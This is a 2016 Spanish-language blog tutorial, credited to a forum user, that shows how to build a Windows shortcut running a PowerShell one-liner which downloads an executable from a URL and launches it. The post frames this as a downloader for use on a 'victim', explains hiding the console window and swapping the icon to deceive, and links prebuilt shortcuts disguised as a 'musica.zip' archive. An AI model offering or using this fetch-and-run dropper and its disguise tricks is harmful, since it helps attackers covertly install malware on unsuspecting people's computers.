---
layout: post
title: "Creando un Downloader con PowerShell"
date: 2016-03-18
tags: ["2016"]
---


Bueno este tutorial es de mi amigo Mad-Antrax el cual es puso en el foro el hacker.net<br />
<br />
como funcionara nuestro downloader, para eso crearemos un acceso directo en el cual le pondremos la siguiente linea:<br />
<br />
<div style="overflow-x: scroll;overflow-y: hidden;background-color: #333;">
<pre class="prettyprint"><code class="js">&nbsp;&nbsp;   
C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -command "&amp;{$dec=$env:userprofile+'\tmp.exe';(New-Object System.Net.WebClient).Downloadfile('https://live.sysinternals.com/procexp.exe',$dec);Start-Process $dec}"
</code></pre></div>
<br />
bueno primero creamos el acceso directo, yo lo creare en mi escritorio<br />
<br />
doy clic derecho, luego en nuevo y crear acceso directo:<br />
<br />
<br />
<div class="separator" style="clear: both; text-align: center;">
<a href="https://blogger.googleusercontent.com/img/b/R29vZ2xl/AVvXsEg2PBRgiKI3NWAiglj6oUEDzJvLgjTo21Ln5uZhhnY_f7tQesWbaMwXnIWYuoNNIm2QYdboAybiOw8lrP8UNyEHRhASg6C2gLAusWhrNFLj4lQjFTdlyimfr_jzwZvoN8jt7s7vvA3cxvM/s1600/troll.png" imageanchor="1" style="margin-left: 1em; margin-right: 1em;"><img border="0" height="336" src="https://blogger.googleusercontent.com/img/b/R29vZ2xl/AVvXsEg2PBRgiKI3NWAiglj6oUEDzJvLgjTo21Ln5uZhhnY_f7tQesWbaMwXnIWYuoNNIm2QYdboAybiOw8lrP8UNyEHRhASg6C2gLAusWhrNFLj4lQjFTdlyimfr_jzwZvoN8jt7s7vvA3cxvM/s400/troll.png" width="400" /></a></div>
<br />
<br />
luego nos aparecerá la siguiente ventana y pegamos la linea anterior:<br />
<br />
<br />
<div class="separator" style="clear: both; text-align: center;">
<a href="https://blogger.googleusercontent.com/img/b/R29vZ2xl/AVvXsEh9TyVt4y2lYlX7s804FEaw_ei-IVwANzO1U21Wx8iJSlA1rWbgK8P2azOrSE9O-t9fULo5G7B250E9RT6Iggzc0FrwSX6Ox46c4T_ao4Ug8S-CiVsRpwvn3OApQmufpaGwey_wzDW6PvY/s1600/troll.png" imageanchor="1" style="margin-left: 1em; margin-right: 1em;"><img border="0" height="288" src="https://blogger.googleusercontent.com/img/b/R29vZ2xl/AVvXsEh9TyVt4y2lYlX7s804FEaw_ei-IVwANzO1U21Wx8iJSlA1rWbgK8P2azOrSE9O-t9fULo5G7B250E9RT6Iggzc0FrwSX6Ox46c4T_ao4Ug8S-CiVsRpwvn3OApQmufpaGwey_wzDW6PvY/s400/troll.png" width="400" /></a></div>
<br />
<br />
después de eso daremos clic en siguiente y para luego clic en finalizar.<br />
<br />
ahora lo pueden ejecutar asiendo doble clic sobre el, al principio nos mostrara una ventana negra pero eso se puede arreglar con tan solo modificando las propiedades del acceso directo<br />
<br />
<div class="separator" style="clear: both; text-align: center;">
<a href="https://blogger.googleusercontent.com/img/b/R29vZ2xl/AVvXsEhAFAHKeWnwj-Tju0iBkmf8bPdr39GmmSu3uzyl1hPSuSv15U9jEl206oiPwPohoTlw-3Zxzx6JGnNGvVF6JwEQhDZoWjyMzGeeng6ipyr26m1nOIpn_l_2nAq_mn0Wj6CgUVIUl_3cycY/s1600/troll.png" imageanchor="1" style="margin-left: 1em; margin-right: 1em;"><img border="0" height="320" src="https://blogger.googleusercontent.com/img/b/R29vZ2xl/AVvXsEhAFAHKeWnwj-Tju0iBkmf8bPdr39GmmSu3uzyl1hPSuSv15U9jEl206oiPwPohoTlw-3Zxzx6JGnNGvVF6JwEQhDZoWjyMzGeeng6ipyr26m1nOIpn_l_2nAq_mn0Wj6CgUVIUl_3cycY/s320/troll.png" width="235" /></a></div>
<br />
<br />
ahora si quieren engañar ala victima pueden cambiarle el icono al acceso directo, en la imagen de arriba lo señalo.<br />
<br />
<br />
Este es el link de Mad-Antrax que es puso en el foro, en el cual podrán descargar el acceso directo ya hecho:<br />
<br />
<a href="http://www.mediafire.com/download/kj3mtepo8h6zypu/musica.zip">http://www.mediafire.com/download/kj3mtepo8h6zypu/musica.zip</a><br />
<br />
pero por si el link se cae pondré el mio y perdonen si le pongo acortador:<br />
<br />
<a href="http://www.mediafire.com/download/nrxh78y25n6tqw0/musica.zip">http://www.mediafire.com/download/nrxh78y25n6tqw0/musica.zip</a><br />
<br />
Bueno saludos Flamer<br />
<br />
<br />
<br />
<br />
<br />